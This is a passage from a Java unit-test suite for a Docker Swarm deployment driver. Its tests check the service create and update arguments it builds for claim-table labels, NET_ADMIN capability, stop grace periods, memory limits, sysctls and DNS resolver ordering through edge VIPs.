    assertEquals(List.of("qits-private"), dnsArguments(update, "--network-rm"), update.toString());
    assertEquals(List.of(), dnsArguments(update, "--network-add"));
    assertTrue(update.containsAll(List.of("--update-order", "start-first")), update.toString());
    assertTrue(
        dnsArguments(update, "--label-rm").contains(DeploymentDriver.PLACEMENT_LABEL),
        update.toString());
  }

  // --- QITS_PUBLIC_CLAIM_TABLE (qits-3523) -------------------------------------------------------

  private static final String TABLE =
      "{\"version\":7,\"claims\":[{\"principal\":\"application:qits-docs\","
          + "\"application\":\"qits-docs\",\"environment\":\"dev\","
          + "\"deployedVersion\":\"2026.1208.1\",\"prefix\":\"/docs\"}],\"refused\":[]}";

  @Test
  void thePublicNameServiceIsHandedItsClaimTableAndBothDigestsAsLabels() {
    SwarmDeploymentDriver driver = driver();
    driver.trustAnchors = anchors(new AtomicReference<>(BUNDLE));
    DeploymentDriver.ServiceSpec spec = isolatedPublicHost();
    spec = spec.withAccess(spec.access().withPublicClaimTable(TABLE));

    List<String> create = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
    assertTrue(create.contains("QITS_PUBLIC_CLAIM_TABLE=" + TABLE), create.toString());
    List<String> labels = after(create, "--label");
    assertTrue(
        labels.contains(
            DeploymentDriver.PUBLIC_CLAIMS_LABEL + "=" + PublicClaimTables.digestOfBody(TABLE)),
        labels.toString());
    assertTrue(
        labels.contains(
            DeploymentDriver.TRUST_ANCHORS_LABEL + "=" + driver.trustAnchorsDigest().orElseThrow()),
        labels.toString());

    List<String> update = driver.buildUpdateArgv(spec, "dev-qits-gateway");
    assertTrue(
        update.containsAll(List.of("--env-add", "QITS_PUBLIC_CLAIM_TABLE=" + TABLE)),
        update.toString());
  }

  @Test
  void theTableIsTheDeployersOwnSoAnUpdateWithoutOneKeepsIt() {
    assertTrue(DeploymentDriver.DEPLOYER_OWN_VARIABLES.contains("QITS_PUBLIC_CLAIM_TABLE"));
    assertTrue(driver().keptWhenUnstated("QITS_PUBLIC_CLAIM_TABLE"));
    SwarmDeploymentDriver driver = driver();
    List<String> update = driver.buildUpdateArgv(isolatedPublicHost(), "dev-qits-gateway");
    assertFalse(update.stream().anyMatch(a -> a.startsWith("QITS_PUBLIC_CLAIM_TABLE")));
    assertFalse(dnsArguments(update, "--label-rm").contains(DeploymentDriver.PUBLIC_CLAIMS_LABEL));
  }

  @Test
  void noOtherServiceIsHandedATableAndALeftoverLabelIsRemoved() {
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec = spec();
    spec = spec.withAccess(spec.access().withPublicClaimTable(TABLE));

    List<String> update = driver.buildUpdateArgv(spec, "dev-qits-gateway");
    assertFalse(update.stream().anyMatch(a -> a.startsWith("QITS_PUBLIC_CLAIM_TABLE")));
    assertTrue(dnsArguments(update, "--label-rm").contains(DeploymentDriver.PUBLIC_CLAIMS_LABEL));
    assertTrue(dnsArguments(update, "--label-rm").contains(DeploymentDriver.TRUST_ANCHORS_LABEL));
  }

  @Test
  void qitsPublicGetsNetAdminItsHostPortStopFirstAndNoUserOfOurs() {
    // qits-3523: the host locks its own egress at start. It needs NET_ADMIN (cap_add), its port 443
    // in host mode, and a stop-first update; it runs as its image's user, so the deployer must set
    // none (it never sets --user on any service).
    DeploymentDriver.ServiceSpec base = isolatedPublicHost();
    DeploymentDriver.ServiceSpec spec =
        new DeploymentDriver.ServiceSpec(
                base.environmentId(),
                base.environmentName(),
                base.applicationId(),
                base.applicationName(),
                base.deploymentId(),
                base.commitSha(),
                base.version(),
                base.deploymentName(),
                base.wireAlias(),
                base.networks(),
                base.imageRef(),
                base.healthPath(),
                base.healthCmd(),
                base.availableOnEnv(),
                DeploymentDriver.UpdateOrder.STOP_FIRST,
                DeploymentDriver.PublishMode.HOST,
                base.resources(),
                base.volumes(),
                base.stopGracePeriod(),
                new DeclaredShape(List.of(), List.of("443:8443"), List.of(), List.of("NET_ADMIN")),
                base.renamedFrom(),
                base.takesOverPredecessor(),
                DeploymentDriver.Exposure.ISOLATED)
            .withResources(base.resources())
            .withAccess(base.access());
    SwarmDeploymentDriver driver = driver();

    List<String> create = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
    assertEquals(List.of("NET_ADMIN"), afterEach(create, "--cap-add"), create.toString());
    assertTrue(
        create.containsAll(List.of("--publish", "published=443,target=8443,mode=host")),
        create.toString());
    assertTrue(create.containsAll(List.of("--update-order", "stop-first")), create.toString());
    for (String flag : List.of("--user", "-u", "--group", "--cap-drop")) {
      assertFalse(create.contains(flag), flag + " in " + create);
    }

    List<String> update = driver.buildUpdateArgv(spec, "dev-qits-gateway");
    assertEquals(List.of("NET_ADMIN"), afterEach(update, "--cap-add"), update.toString());
    assertTrue(update.containsAll(List.of("--update-order", "stop-first")), update.toString());
    assertFalse(update.contains("--user"), update.toString());
  }

  @Test
  void anIsolatedServiceAlreadyOnNoNetworkIsAPlainUpdate() {
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("");

    driver.apply(exposed(DeploymentDriver.Exposure.ISOLATED));

    assertTrue(cli.matching("service rm").isEmpty());
    assertEquals(List.of(), dnsArguments(cli.matching("service update"), "--network-rm"));
  }

  @Test
  void aNetworkInspectThatCannotAnswerRecreatesNothing() {
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("flatnetid0000000000000001\n");
    cli.script(SwarmDeploymentDriver.SPEC_NETWORK_TARGETS_FORMAT, result(1, "Error: daemon busy"));

    driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertTrue(cli.matching("service rm").isEmpty());
  }

  @Test
  void anEmptyNetworkListOrAnUnresolvableNetworkRecreatesNothing() {
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("");
    driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));
    assertTrue(cli.matching("service rm").isEmpty(), "an empty answer is no answer");

    SwarmDeploymentDriver unresolved = driver();
    scriptLiveNetworks("flatnetid0000000000000001\n");
    cli.script(
        "network inspect --format {{.ID}} qits-private", result(1, "Error: No such network"));
    unresolved.apply(exposed(DeploymentDriver.Exposure.PRIVATE));
    assertTrue(cli.matching("service rm").isEmpty(), "a desired network it cannot resolve");

    SwarmDeploymentDriver strangers = driver();
    scriptLiveNetworks("idofsomethingelse00000004\n");
    strangers.apply(exposed(DeploymentDriver.Exposure.PRIVATE));
    assertTrue(cli.matching("service rm").isEmpty(), "no live line resolved to a managed network");
  }

  @Test
  void aSelfUpdateIsNeverRecreatedOverItsNetworks() {
    SwarmDeploymentDriver driver = driver();
    driver.hostnameFile = hostnameFile("task-container-id");
    scriptLiveNetworks("flatnetid0000000000000001\n");
    cli.script("Config.Labels", result(0, "dev-qits-gateway"));

    DeploymentDriver.ApplyResult applied = driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertEquals(DeploymentDriver.ApplyOutcome.HANDED_OFF, applied.outcome());
    assertTrue(cli.matching("service rm").isEmpty(), "never its own service");
    // It moves itself in place instead (qits-2119): the update states the networks it changes.
    List<String> update = cli.matching("service update");
    assertTrue(update.containsAll(List.of("--network-rm", "qits-net")), update.toString());
    assertTrue(update.containsAll(List.of("--network-add", "name=qits-private")), update.toString());
  }

  @Test
  void theLiveExposureIsReadOffTheManagedNetworks() {
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("flatnetid0000000000000001\n");
    assertEquals(Optional.of(DeploymentDriver.Exposure.PUBLIC), driver.liveExposure("dev-qits-gateway"));

    scriptLiveNetworks("privnetid0000000000000002\n");
    assertEquals(
        Optional.of(DeploymentDriver.Exposure.PRIVATE), driver.liveExposure("dev-qits-gateway"));

    scriptLiveNetworks("flatnetid0000000000000001\nprivnetid0000000000000002\n");
    assertEquals(
        Optional.empty(),
        driver.liveExposure("dev-qits-gateway"),
        "on the two is drift, never adopted as an exposure (qits-2174)");

    scriptLiveNetworks("");
    assertEquals(Optional.empty(), driver.liveExposure("dev-qits-gateway"), "cannot say");
  }

  @Test
  void theStopGracePeriodIsReadBackAsNanoseconds() {
    // qits-edge-private's own `stop_grace_period: 10m` (qits-2228) — the ten minutes a database
    // move has to wait out rather than giving up after its own fixed stop-timeout.
    SwarmDeploymentDriver driver = driver();
    cli.script(
        "--format {{json .Spec.TaskTemplate.ContainerSpec.StopGracePeriod}} dev-qits-edge-private",
        result(0, "600000000000\n"));

    assertEquals(
        Optional.of(Duration.ofMinutes(10)), driver.stopGracePeriod("dev-qits-edge-private"));
  }

  @Test
  void theStopGracePeriodReadsGoDurationTextToo() {
    // What a plain template printed for dev-qits-edge on 2026-11-14: Go duration text, which the
    // first reader took for nothing, so the edge's rename aborted after the two-minute floor.
    SwarmDeploymentDriver driver = driver();
    cli.script(".Spec.TaskTemplate.ContainerSpec.StopGracePeriod", result(0, "10m0s\n"));
    assertEquals(Optional.of(Duration.ofMinutes(10)), driver.stopGracePeriod("dev-qits-edge"));

    assertEquals(90_000_000_000L, SwarmDeploymentDriver.goDurationNanos("1m30s"));
    assertEquals(1_500_000_000L, SwarmDeploymentDriver.goDurationNanos("1.5s"));
    assertEquals(500_000_000L, SwarmDeploymentDriver.goDurationNanos("500ms"));
    assertEquals(-1L, SwarmDeploymentDriver.goDurationNanos("ten minutes"));
  }

  @Test
  void aJsonNullStopGracePeriodAnswersEmpty() {
    SwarmDeploymentDriver driver = driver();
    cli.script(".Spec.TaskTemplate.ContainerSpec.StopGracePeriod", result(0, "null\n"));
    assertTrue(driver.stopGracePeriod("dev-qits-gateway").isEmpty());
  }

  @Test
  void aServiceWithNoStopGracePeriodStatedAnswersEmptyRatherThanZero() {
    SwarmDeploymentDriver driver = driver();
    cli.script(".Spec.TaskTemplate.ContainerSpec.StopGracePeriod", result(0, "<no value>"));

    assertTrue(driver.stopGracePeriod("dev-qits-gateway").isEmpty());

    SwarmDeploymentDriver zero = driver();
    cli.script(".Spec.TaskTemplate.ContainerSpec.StopGracePeriod", result(0, "0\n"));
    assertTrue(zero.stopGracePeriod("dev-qits-gateway").isEmpty(), "zero reads as unstated, never deliberate");
  }

  @Test
  void aRuntimeThatCannotAnswerTheStopGracePeriodAnswersEmpty() {
    SwarmDeploymentDriver driver = driver();
    cli.script(
        ".Spec.TaskTemplate.ContainerSpec.StopGracePeriod", result(1, "Error: no such service"));

    assertTrue(driver.stopGracePeriod("dev-qits-gateway").isEmpty());
  }

  // --- cap_add (qits-1976) ------------------------------------------------------------------------

  /** {@link #spec()} granting {@code NET_ADMIN} through its declared shape. */
  private DeploymentDriver.ServiceSpec withNetAdmin() {
    DeploymentDriver.ServiceSpec base = exposed(DeploymentDriver.Exposure.PUBLIC);
    return new DeploymentDriver.ServiceSpec(
        base.environmentId(),
        base.environmentName(),
        base.applicationId(),
        base.applicationName(),
        base.deploymentId(),
        base.commitSha(),
        base.version(),
        base.deploymentName(),
        base.wireAlias(),
        base.networks(),
        "registry.qits.dev.localhost:8080/qits/qits-edge:" + VERSION,
        base.healthPath(),
        base.healthCmd(),
        base.availableOnEnv(),
        base.updateOrder(),
        base.publishMode(),
        base.resources(),
        base.volumes(),
        base.stopGracePeriod(),
        new DeclaredShape(List.of(), List.of(), List.of(), List.of("NET_ADMIN")),
        base.renamedFrom(),
        base.takesOverPredecessor(),
        base.exposure());
  }

  @Test
  void aGrantedCapabilityIsAddedOnTheCreate() {
    List<String> argv =
        driver().buildCreateArgv(withNetAdmin(), "dev-qits-gateway", List.of("qits-net"));

    int at = argv.indexOf("--cap-add");
    assertTrue(at > 0, argv.toString());
    assertEquals("NET_ADMIN", argv.get(at + 1));
    assertEquals(1, argv.stream().filter("--cap-add"::equals).count());
    assertEquals(
        "registry.qits.dev.localhost:8080/qits/qits-edge:" + VERSION,
        argv.get(argv.size() - 1),
        "the variant's image, whatever the application is called");
  }

  @Test
  void aGrantedCapabilityIsRestatedOnTheUpdateBecauseCapAddIsIdempotent() {
    SwarmDeploymentDriver driver = driver();
    cli.script(SwarmDeploymentDriver.SPEC_CAPABILITIES_FORMAT, result(0, "CAP_NET_ADMIN\n"));

    List<String> argv = driver.buildUpdateArgv(withNetAdmin(), "dev-qits-gateway");

    int at = argv.indexOf("--cap-add");
    assertTrue(at > 0, argv.toString());
    assertEquals("NET_ADMIN", argv.get(at + 1));
    assertFalse(argv.contains("--cap-drop"), argv.toString());
  }

  @Test
  void aServiceThatGrantsNoCapabilityIsGivenNoFlagAndAnUndeclaredOneIsNeverDropped() {
    SwarmDeploymentDriver driver = driver();
    cli.script(SwarmDeploymentDriver.SPEC_CAPABILITIES_FORMAT, result(0, "CAP_NET_ADMIN\n"));

    List<String> update = driver.buildUpdateArgv(spec(), "dev-qits-gateway");
    List<String> create = driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));

    assertFalse(update.contains("--cap-add"), update.toString());
    assertFalse(update.contains("--cap-drop"), "a removal is logged, never performed");
    assertFalse(create.contains("--cap-add"), create.toString());
  }

  @Test
  void aCapabilityOutsideTheClosedListIsRefusedAtTheArgv() {
    DeploymentDriver.ServiceSpec base = withNetAdmin();
    DeploymentDriver.ServiceSpec forged =
        new DeploymentDriver.ServiceSpec(
            base.environmentId(), base.environmentName(), base.applicationId(),
            base.applicationName(), base.deploymentId(), base.commitSha(), base.version(),
            base.deploymentName(), base.wireAlias(), base.networks(), base.imageRef(),
            base.healthPath(), base.healthCmd(), base.availableOnEnv(), base.updateOrder(),
            base.publishMode(), base.resources(), base.volumes(), base.stopGracePeriod(),
            new DeclaredShape(List.of(), List.of(), List.of(), List.of("SYS_ADMIN")),
            base.renamedFrom(), base.takesOverPredecessor(), base.exposure());

    assertThrows(
        ServiceExtras.Refused.class,
        () -> driver().buildCreateArgv(forged, "dev-qits-gateway", List.of("qits-net")));
  }

  // --- memory: from deployments.yml (qits-2986) ---------------------------------------------------

  private DeploymentDriver.ServiceSpec withMemory(String memory) {
    return withShape(
        spec(),
        new DeclaredShape(List.of(), List.of(), List.of(), List.of(), List.of(), 1, memory));
  }

  @Test
  void aDeclaredMemoryLimitReachesTheCreate() {
    List<String> argv =
        driver().buildCreateArgv(withMemory("512m"), "dev-qits-gateway", List.of("qits-net"));

    assertEquals(List.of("512m"), valuesOf(argv, "--limit-memory"), argv.toString());
  }

  @Test
  void aDeclaredMemoryLimitIsRestatedOnTheUpdateSoAChangedValueRollsOut() {
    List<String> argv = driver().buildUpdateArgv(withMemory("1g"), "dev-qits-gateway");

    assertEquals(List.of("1g"), valuesOf(argv, "--limit-memory"), argv.toString());
  }

  @Test
  void aServiceThatDeclaresNoMemoryIsGivenNoLimit() {
    SwarmDeploymentDriver driver = driver();

    List<String> create = driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));
    List<String> update = driver.buildUpdateArgv(spec(), "dev-qits-gateway");

    assertFalse(create.contains("--limit-memory"), create.toString());
    assertFalse(update.contains("--limit-memory"), update.toString());
  }

  @Test
  void aMemoryLimitOutsideTheGrammarIsRefusedAtTheArgv() {
    assertThrows(
        ServiceExtras.Refused.class,
        () ->
            driver()
                .buildCreateArgv(withMemory("512m,x"), "dev-qits-gateway", List.of("qits-net")));
    assertThrows(
        ServiceExtras.Refused.class,
        () -> driver().buildUpdateArgv(withMemory("0"), "dev-qits-gateway"));
  }

  // --- sysctls (qits-1976) ------------------------------------------------------------------------

  private static final List<String> FORWARDING_OFF =
      List.of(
          "net.ipv4.ip_forward=0", "net.ipv4.conf.all.forwarding=0", "net.ipv6.conf.all.forwarding=0");

  /** {@link #withNetAdmin()} also setting {@code sysctls}. */
  private DeploymentDriver.ServiceSpec withSysctls(List<String> sysctls) {
    DeploymentDriver.ServiceSpec base = withNetAdmin();
    return new DeploymentDriver.ServiceSpec(
        base.environmentId(), base.environmentName(), base.applicationId(),
        base.applicationName(), base.deploymentId(), base.commitSha(), base.version(),
        base.deploymentName(), base.wireAlias(), base.networks(), base.imageRef(),
        base.healthPath(), base.healthCmd(), base.availableOnEnv(), base.updateOrder(),
        base.publishMode(), base.resources(), base.volumes(), base.stopGracePeriod(),
        new DeclaredShape(List.of(), List.of(), List.of(), List.of("NET_ADMIN"), sysctls),
        base.renamedFrom(), base.takesOverPredecessor(), base.exposure());
  }

  /** The values following each occurrence of {@code flag}, in order. */
  private static List<String> valuesOf(List<String> argv, String flag) {
    List<String> values = new ArrayList<>();
    for (int i = 0; i < argv.size() - 1; i++) {
      if (flag.equals(argv.get(i))) {
        values.add(argv.get(i + 1));
      }
    }
    return values;
  }

  @Test
  void declaredSysctlsAreSetOnTheCreate() {
    List<String> argv =
        driver()
            .buildCreateArgv(withSysctls(FORWARDING_OFF), "dev-qits-gateway", List.of("qits-net"));

    assertEquals(FORWARDING_OFF, valuesOf(argv, "--sysctl"));
    assertFalse(argv.contains("--sysctl-add"), argv.toString());
  }

  @Test
  void declaredSysctlsAreRestatedOnTheUpdateBecauseSysctlAddIsIdempotent() {
    SwarmDeploymentDriver driver = driver();
    cli.script(SwarmDeploymentDriver.SPEC_CAPABILITIES_FORMAT, result(0, "CAP_NET_ADMIN\n"));

    List<String> argv = driver.buildUpdateArgv(withSysctls(FORWARDING_OFF), "dev-qits-gateway");

    assertEquals(FORWARDING_OFF, valuesOf(argv, "--sysctl-add"));
    assertFalse(argv.contains("--sysctl"), argv.toString());
    assertFalse(argv.contains("--sysctl-rm"), argv.toString());
  }

  @Test
  void aServiceThatSetsNoSysctlIsGivenNoSysctlFlag() {
    SwarmDeploymentDriver driver = driver();

    List<String> create = driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));
    List<String> update = driver.buildUpdateArgv(spec(), "dev-qits-gateway");

    for (List<String> argv : List.of(create, update)) {
      assertTrue(argv.stream().noneMatch(arg -> arg.startsWith("--sysctl")), argv.toString());
    }
  }

  @Test
  void aSysctlOutsideTheClosedListIsRefusedAtTheArgv() {
    DeploymentDriver.ServiceSpec forged = withSysctls(List.of("net.ipv4.ip_forward=1"));

    assertThrows(
        ServiceExtras.Refused.class,
        () -> driver().buildCreateArgv(forged, "dev-qits-gateway", List.of("qits-net")));
    assertThrows(
        ServiceExtras.Refused.class, () -> driver().buildUpdateArgv(forged, "dev-qits-gateway"));
  }

  // --- D1: private and both services resolve through the private edge (qits-2117) --------------

  private static final String PRIVATE_NET_ID = "privnetid0000000000000002";

  /** A resolv.conf of the suite's own, written to a temp file. */
  private static Path resolvConf(String text) {
    try {
      Path file = Files.createTempFile("qits-resolv", ".conf");
      file.toFile().deleteOnExit();
      Files.writeString(file, text);
      return file;
    } catch (IOException e) {
      throw new IllegalStateException(e);
    }
  }

  /** The 12-character, truncated id {@code service ls -q} answers for {@code edgesvc0001}. */
  private static final String PRIVATE_EDGE_SHORT_ID = "edgesvc0001";

  /** The private overlay, exactly one qits-edge-private service, and its VIP on the overlay. */
  private void scriptPrivateEdge(String vip) {
    cli.script(
        "network inspect --format {{.Id}} qits-private", result(0, PRIVATE_NET_ID + "\n"));
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name=qits-edge-private",
        result(0, PRIVATE_EDGE_SHORT_ID + "\n"));
    cli.script(
        SwarmDeploymentDriver.SERVICE_NAME_FORMAT + " " + PRIVATE_EDGE_SHORT_ID,
        result(0, "dev-qits-edge-private\n"));
    cli.script(
        "Endpoint.VirtualIPs",
        result(0, "flatnetid0000000000000001 10.0.1.4/24\n" + PRIVATE_NET_ID + " " + vip + "/20\n"));
  }

  /** A driver whose own upstreams are 9.9.9.9 then 1.1.1.1, behind docker's embedded resolver. */
  private SwarmDeploymentDriver driverWithUpstreams() {
    SwarmDeploymentDriver driver = driver();
    driver.resolvConf =
        resolvConf(
                "# Generated by Docker Engine.\n"
                    + "nameserver 127.0.0.11\n"
                    + "options ndots:0\n\n"
                    + "# Based on host file: '/etc/resolv.conf' (internal resolver)\n"
                    + "# ExtServers: [host(127.0.0.53) 9.9.9.9 1.1.1.1]\n")
            .toString();
    return driver;
  }

  /** Another application of the same shape: its name, its address, its exposure. */
  private DeploymentDriver.ServiceSpec shaped(
      String application,
      String alias,
      DeploymentDriver.Exposure exposure,
      DeploymentDriver.UpdateOrder order,
      List<DeploymentDriver.VolumeMount> volumes) {
    DeploymentDriver.ServiceSpec base = spec();
    return new DeploymentDriver.ServiceSpec(
        base.environmentId(),
        base.environmentName(),
        base.applicationId(),
        application,
        base.deploymentId(),
        base.commitSha(),
        base.version(),
        base.deploymentName(),
        alias,
        base.networks(),
        base.imageRef(),
        base.healthPath(),
        base.healthCmd(),
        base.availableOnEnv(),
        order,
        base.publishMode(),
        base.resources(),
        volumes,
        base.stopGracePeriod(),
        base.shape(),
        base.renamedFrom(),
        base.takesOverPredecessor(),
        exposure);
  }

  private DeploymentDriver.ServiceSpec shaped(
      String application, String alias, DeploymentDriver.Exposure exposure) {
    return shaped(
        application, alias, exposure, DeploymentDriver.UpdateOrder.START_FIRST, List.of());
  }

  private static List<String> dnsArguments(List<String> argv, String flag) {
    List<String> arguments = new ArrayList<>();
    for (int index = 0; index < argv.size() - 1; index++) {
      if (flag.equals(argv.get(index))) {
        arguments.add(argv.get(index + 1));
      }
    }
    return arguments;
  }

  @Test
  void aPrivateServiceIsCreatedWithTheEdgesVipFirstAndTheUpstreamsAfterIt() {
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptPrivateEdge("10.231.0.5");
    DeploymentDriver.ServiceSpec spec = exposed(DeploymentDriver.Exposure.PRIVATE);

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertEquals(
        List.of("10.231.0.5", "9.9.9.9", "1.1.1.1"),
        dnsArguments(argv, "--dns"),
        "the VIP, then the upstreams; host(127.0.0.53) is loopback and dropped: " + argv);
  }


  @Test
  void aPublicServiceGetsNoResolverAndAsksNothing() {
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptPrivateEdge("10.231.0.5");

    List<String> argv = driver.buildCreateArgv(spec(), "dev-qits-gateway", driver.collapse(spec()));

    assertEquals(List.of(), dnsArguments(argv, "--dns"));
    assertEquals(0, cli.count("service ls"), "a public service spends no CLI call on the edge");
  }

  @Test
  void theResolverApplicationsAndPublicServicesGetNoResolver() {
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptPrivateEdge("10.231.0.5");

    // The two private ones are this driver's resolver applications; the third is public.
    for (DeploymentDriver.ServiceSpec edge :
        List.of(
            shaped("qits-edge-private", "dev-qits-edge-private", DeploymentDriver.Exposure.PRIVATE),
            shaped("qits-edge-overlay", "dev-qits-edge-overlay", DeploymentDriver.Exposure.PRIVATE),
            shaped("qits-edge", "dev-qits-edge", DeploymentDriver.Exposure.PUBLIC))) {
      List<String> argv = driver.buildCreateArgv(edge, edge.wireAlias(), driver.collapse(edge));
      assertEquals(List.of(), dnsArguments(argv, "--dns"), edge.applicationName());
      assertFalse(driver.wantsPrivateEdgeResolvers(edge), edge.applicationName());
    }
  }

  @Test
  void anApplicationNamedLikeAnEdgeIsAnOrdinaryPrivateService() {
    // qits-3261: the edges are retired, so no name is special any more. A private service called
    // qits-edge-<something> resolves through qits-dns like every other one.
    SwarmDeploymentDriver driver = dnsFirstDriver();
    driver.resolverApplications = Optional.of(List.of("qits-dns"));
    cli.script(
        "network inspect --format {{.Id}} qits-private", result(0, PRIVATE_NET_ID + "\n"));
    scriptQitsDns("10.231.0.12");

    for (String name : List.of("qits-edge-private", "qits-edge-overlay", "qits-edge-next")) {
      DeploymentDriver.ServiceSpec spec =
          shaped(name, "dev-" + name, DeploymentDriver.Exposure.PRIVATE);
      assertTrue(driver.wantsPrivateEdgeResolvers(spec), name);
      List<String> argv = driver.buildCreateArgv(spec, spec.wireAlias(), driver.collapse(spec));
      assertEquals("10.231.0.12", dnsArguments(argv, "--dns").get(0), name + " " + argv);
    }
  }

  @Test
  void theUpstreamsAreDerivedFromTheResolverApplicationsAloneNeverFromTheEdge() {
    // qits-3261: before, qits-edge's own resolv.conf was the last place asked.
    SwarmDeploymentDriver driver = driver();
    driver.resolverApplications = Optional.of(List.of("qits-dns"));
    driver.resolvConf = resolvConf("nameserver 127.0.0.11\n").toString();
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name=qits-dns", result(0, ""));

    SwarmDeploymentDriver.UpstreamDerivation derived =
        driver.derivedUpstreams(
            new SwarmDeploymentDriver.EdgeVip("10.231.0.12", null, false, "qits-dns"));

    assertEquals(List.of(), derived.servers());
    assertEquals(1, derived.misses().size(), derived.misses().toString());
    assertTrue(derived.misses().get(0).startsWith("qits-dns:"), derived.misses().toString());
    assertEquals(0, cli.count("app-name=qits-edge"), cli.calls.toString());
  }

  // --- qits-2304: the overlay edge is the preferred resolver -----------------------------------

  private static final String OVERLAY_LS =
      "service ls -q --filter label=qits.platform.deployments.app-name=qits-edge-overlay";

  /**
   * Exactly one qits-edge-overlay service and its VIP on the overlay. Call it BEFORE {@link
   * #scriptPrivateEdge}: the scripted keys match in the order they were first put, and the private
   * edge's VIP key matches every inspect.
   */
  private void scriptOverlayEdge(String vip) {
    cli.script(OVERLAY_LS, result(0, "overlaysvc0001\n"));
    cli.script(
        " overlaysvc0001",
        result(0, "flatnetid0000000000000001 10.0.1.7/24\n" + PRIVATE_NET_ID + " " + vip + "/20\n"));
  }

  @Test
  void aDeployedOverlayEdgeIsTheFirstResolver() {
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptOverlayEdge("10.231.0.8");
    scriptPrivateEdge("10.231.0.5");
    DeploymentDriver.ServiceSpec spec = exposed(DeploymentDriver.Exposure.PRIVATE);

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertEquals(
        List.of("10.231.0.8", "9.9.9.9", "1.1.1.1"),
        dnsArguments(argv, "--dns"),
        "the overlay edge's VIP, not the private edge's: " + argv);
    assertEquals(
        0,
        cli.count("app-name=qits-edge-private"),
        "the private edge is not even asked once the overlay edge answered");
  }

  @Test
  void noOverlayEdgeYetFallsBackToThePrivateEdge() {
    SwarmDeploymentDriver driver = driverWithUpstreams();
    cli.script(OVERLAY_LS, result(0, ""));
    scriptPrivateEdge("10.231.0.5");
    DeploymentDriver.ServiceSpec spec = exposed(DeploymentDriver.Exposure.PRIVATE);

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertEquals(List.of("10.231.0.5", "9.9.9.9", "1.1.1.1"), dnsArguments(argv, "--dns"));
    assertEquals(1, cli.count(OVERLAY_LS), "the preferred edge was asked first");
  }

  @Test
  void anOverlayEdgeThatCannotBeReadNeverFallsThroughToThePrivateEdge() {
    // A passing failure must not hand a live service the fallback VIP: its drift would recreate it
    // onto qits-edge-private now and back onto the overlay edge at the next deployment.
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptLiveNetworks(PRIVATE_NET_ID + "\n");
    cli.script(OVERLAY_LS, result(1, "Cannot connect to the Docker daemon"));
    scriptPrivateEdge("10.231.0.5");
    cli.script(
        SwarmDeploymentDriver.SPEC_DNS_FORMAT,
        result(0, "{\"Nameservers\":[\"10.231.0.8\",\"9.9.9.9\",\"1.1.1.1\"]}\n"));
    DeploymentDriver.ServiceSpec spec = exposed(DeploymentDriver.Exposure.PRIVATE);

    SwarmDeploymentDriver.Resolvers resolvers = driver.privateEdgeResolvers(spec);
    assertFalse(resolvers.found());
    assertTrue(resolvers.why().contains("Cannot connect"), resolvers.why());

    driver.apply(spec);
    assertTrue(cli.matching("service rm").isEmpty(), "no wanted list, so no resolver drift");

    // Two overlay edges is no answer either.
    SwarmDeploymentDriver twice = driverWithUpstreams();
    cli.script(OVERLAY_LS, result(0, "overlaysvc0001\noverlaysvc0002\n"));
    scriptPrivateEdge("10.231.0.5");
    assertFalse(twice.privateEdgeResolvers(spec).found());
  }

  @Test
  void theOverlayEdgesArrivalReappliesThePrivateServicesOntoItsVip() {
    SwarmDeploymentDriver driver = driverWithUpstreams();
    cli.script(OVERLAY_LS, result(0, ""));
    // Its VIP, scripted ahead of the private edge's catch-all key; nobody asks until it is listed.
    cli.script(" overlaysvc0001", result(0, PRIVATE_NET_ID + " 10.231.0.8/20\n"));
    scriptPrivateEdge("10.231.0.5");
    DeploymentDriver.ServiceSpec stt =
        shaped("qits-stt", "dev-qits-stt", DeploymentDriver.Exposure.PRIVATE);
    DeploymentDriver.ServiceSpec overlay =
        shaped("qits-edge-overlay", "dev-qits-edge-overlay", DeploymentDriver.Exposure.PRIVATE);
    cli.script("--format {{.ID}} dev-qits-stt", result(1, "no such service"));
    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, driver.apply(stt).outcome());
    assertEquals(
        List.of("10.231.0.5", "9.9.9.9", "1.1.1.1"),
        dnsArguments(cli.matching("--name dev-qits-stt"), "--dns"),
        "before the overlay edge exists, the private edge's VIP");
    cli.script("--format {{.ID}} dev-qits-edge-overlay", result(1, "no such service"));
    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, driver.apply(overlay).outcome());
    assertTrue(
        dnsArguments(cli.matching("--name dev-qits-edge-overlay"), "--dns").isEmpty(),
        "the overlay edge never resolves through an edge");

    // The overlay edge is up: it now answers the preference walk first.
    cli.script(OVERLAY_LS, result(0, "overlaysvc0001\n"));
    cli.script("--format {{.ID}} dev-qits-stt", result(0, "svc-dev-qits-stt"));
    cli.script(
        SwarmDeploymentDriver.SPEC_DNS_FORMAT + " dev-qits-stt",
        result(0, "{\"Nameservers\":[\"10.231.0.5\",\"9.9.9.9\",\"1.1.1.1\"]}\n"));
    cli.script(
        SwarmDeploymentDriver.UPDATE_STATUS_FORMAT + " dev-qits-edge-overlay",
        result(0, "completed||"));
    cli.calls.clear();

    driver.awaitConverged("dev-qits-edge-overlay", Duration.ofSeconds(5));

    assertEquals(1, cli.count("service rm dev-qits-stt"), cli.calls.toString());
